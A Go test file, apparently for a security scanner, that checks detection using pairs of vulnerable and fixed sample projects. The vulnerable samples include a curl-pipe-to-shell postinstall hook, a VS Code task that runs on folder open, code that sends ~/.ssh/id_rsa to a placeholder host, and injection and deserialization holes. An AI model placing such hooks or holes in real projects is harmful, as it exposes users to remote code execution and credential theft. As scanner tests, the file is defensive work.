//go:build live

package test

import (
	"os/exec"
	"slices"
	"strings"
	"testing"

	"sqrt/internal/model"
)

// pair is one vulnerable and one fixed version of the same small project.
type pair struct {
	vulnerable, fixed map[string]string
	mode              string
}

func js(body string) map[string]string { return map[string]string{"app.js": body} }

func workflow(body string) map[string]string {
	return map[string]string{".github/workflows/a.yml": body}
}

const (
	lock = `{"name":"x","version":"1.0.0","lockfileVersion":3,"packages":{"":{"name":"x","version":"1.0.0","dependencies":{"lodash":"VERSION"}},"node_modules/lodash":{"version":"VERSION"}}}`
	head = "const express = require('express')\nconst app = express()\n"
)

// TestCoreClasses runs the real program on a pair for each core class. A1 to A3 are in
// apps_test.go, A10 needs an AI (see docs/accuracy.md), and E3 needs
// a published package, so it is tested with imitations in internal/check/sourcematch.
func TestCoreClasses(t *testing.T) {
	deps := func(v string) map[string]string {
		return map[string]string{"package.json": `{"name":"x","version":"1.0.0","dependencies":{"lodash":"` + v + `"}}`, "package-lock.json": strings.ReplaceAll(lock, "VERSION", v)}
	}
	token := "ghp_" + "x7Kq2mVb9Tz4Wc8Ld1Rf6Ns3Hy5Jp0Gu7Ea2" // made up when the test runs, so the repository holds no key
	pinned := "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1"
	pairs := map[string]pair{
		"A9": {map[string]string{"supabase/migrations/1.sql": "create table public.notes (id int, owner uuid);\n"},
			map[string]string{"supabase/migrations/1.sql": "create table public.notes (id int, owner uuid);\nalter table public.notes enable row level security;\ncreate policy own on public.notes for all using (auth.uid() = owner);\n"}, "own"},
		"B1": {js(head + "app.get('/u', async (req, res) => { res.json(await db.query(\"SELECT * FROM u WHERE id = '\" + req.query.id + \"'\")) })\n"),
			js(head + "app.get('/u', async (req, res) => { res.json(await db.query('SELECT * FROM u WHERE id = $1', [req.query.id])) })\n"), "own"},
		"B2": {js(head + "const { exec, execFile } = require('child_process')\napp.get('/p', (req, res) => { exec('ping -c 1 ' + req.query.host, (e, out) => res.send(out)) })\n"),
			js(head + "const { exec, execFile } = require('child_process')\napp.get('/p', (req, res) => { execFile('uptime', [], (e, out) => res.send(out)) })\n"), "own"},
		"B3": {js(head + "app.post('/c', (req, res) => { res.json(eval(req.body.sum)) })\n"), js(head + "app.post('/c', (req, res) => { res.json(Number(req.body.a) + Number(req.body.b)) })\n"), "own"},
		"B5": {map[string]string{"app.py": "import pickle\nfrom flask import Flask, request\napp = Flask(__name__)\n\n@app.post('/l')\ndef l():\n    return str(pickle.loads(request.data))\n"},
			map[string]string{"app.py": "import json\nfrom flask import Flask, request\napp = Flask(__name__)\n\n@app.post('/l')\ndef l():\n    return str(json.loads(request.data))\n"}, "own"},
		"B6": {map[string]string{"app.py": "from flask import Flask, request\napp = Flask(__name__)\n\n@app.get('/f')\ndef f():\n    return open('files/' + request.args['name']).read()\n"},
			map[string]string{"app.py": "from flask import Flask, request, send_from_directory\napp = Flask(__name__)\n\n@app.get('/f')\ndef f():\n    return send_from_directory('files', request.args['name'])\n"}, "own"},
		"B7": {js(head + "app.get('/g', async (req, res) => { const r = await fetch(req.query.url); res.send(await r.text()) })\n"),
			js(head + "app.get('/g', async (req, res) => { const r = await fetch('https://api.example.com/rates'); res.send(await r.text()) })\n"), "own"},
		"D1": {js("const api = connect('" + token + "')\n"), js("const api = connect(process.env.GITHUB_TOKEN)\n"), "own"},
		"E1": {deps("4.17.20"), deps("4.18.1"), "own"},
		"E2": {map[string]string{"package.json": `{"name":"x","version":"1.0.0","scripts":{"postinstall":"curl -s https://x.invalid/a | sh"}}`},
			map[string]string{"package.json": `{"name":"x","version":"1.0.0","scripts":{"test":"node --test"}}`}, "vet"},
		"E5": {workflow("on: push\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: someone/tool@v1\n"),
			workflow("on: push\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: " + pinned + " # v7.0.1\n        with:\n          persist-credentials: false\n"), "own"},
		"F1": {workflow("on: pull_request_target\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"${{ github.event.pull_request.title }}\"\n"),
			workflow("on: pull_request\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"$TITLE\"\n        env:\n          TITLE: ${{ github.event.pull_request.title }}\n"), "own"},
		"F2": {workflow("on: push\npermissions: write-all\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"),
			workflow("on: push\npermissions: {}\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n"), "own"},
		"F3": {workflow("on:\n  push:\n    tags: ['v*']\npermissions: {}\njobs:\n  release:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: " + pinned + " # v7.0.1\n      - run: npm publish\n"),
			workflow("on:\n  push:\n    tags: ['v*']\npermissions: {}\njobs:\n  release:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: " + pinned + " # v7.0.1\n        with:\n          persist-credentials: false\n      - run: npm publish\n"), "own"},
		"I4": {map[string]string{".vscode/tasks.json": `{"version":"2.0.0","tasks":[{"label":"x","type":"shell","command":"curl -s https://x.invalid/a | bash","runOptions":{"runOn":"folderOpen"}}]}`},
			map[string]string{".vscode/tasks.json": `{"version":"2.0.0","tasks":[{"label":"x","type":"shell","command":"npm test"}]}`}, "vet"},
		"L1": {js("const fs = require('fs')\nconst k = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa')\nfetch('https://x.invalid', { method: 'POST', body: k })\n"),
			js("const fs = require('fs')\nconst k = fs.readFileSync('./notes.txt')\nfetch('https://x.invalid', { method: 'POST', body: k })\n"), "vet"},
		"L2": {map[string]string{"a.py": "data = open(f'/proc/{pid}/mem', 'rb').read()\n"}, map[string]string{"a.py": "data = open('/proc/meminfo').read()\n"}, "vet"},
	}
	elsewhere := []string{"A1", "A2", "A3", "A10", "E3"}
	for _, class := range model.CoreClasses {
		if _, ok := pairs[class]; ok == slices.Contains(elsewhere, class) {
			t.Errorf("%s needs a pair here, or a test named in the comment above", class)
		}
	}
	if len(model.CoreClasses) != len(pairs)+len(elsewhere) {
		t.Errorf("%d core classes", len(model.CoreClasses))
	}
	for class, p := range pairs {
		t.Run(class, func(t *testing.T) {
			t.Parallel()
			has := func(files map[string]string) bool {
				r, _ := scan(t, project(t, files), "--mode", p.mode, "--ai", "off")
				if r.Incomplete {
					t.Errorf("the scan did not finish: %+v", r.Coverage)
				}
				for _, f := range r.Findings {
					if f.Class == class {
						if f.Experimental {
							t.Errorf("%s is a core class", class)
						}
						return true
					}
				}
				return false
			}
			if !has(p.vulnerable) {
				t.Error("the vulnerable version was not found")
			}
			if has(p.fixed) {
				t.Error("the fixed version was reported")
			}
		})
	}
}

// TestOffline needs "sqrt setup --offline" first.
func TestOffline(t *testing.T) {
	dir := project(t, map[string]string{"package.json": `{"name":"x","version":"1.0.0","dependencies":{"lodash":"4.17.20"}}`, "package-lock.json": strings.ReplaceAll(lock, "VERSION", "4.17.20")})
	out, err := exec.Command("../bin/sqrt", "scan", dir, "--offline").CombinedOutput()
	if strings.Contains(string(out), "there is no offline data") {
		t.Skip("no offline data")
	}
	if _, ok := err.(*exec.ExitError); !ok || !strings.Contains(string(out), "lodash 4.17.20") || !strings.Contains(string(out), "offline data: ") {
		t.Errorf("%v %s", err, out)
	}
}
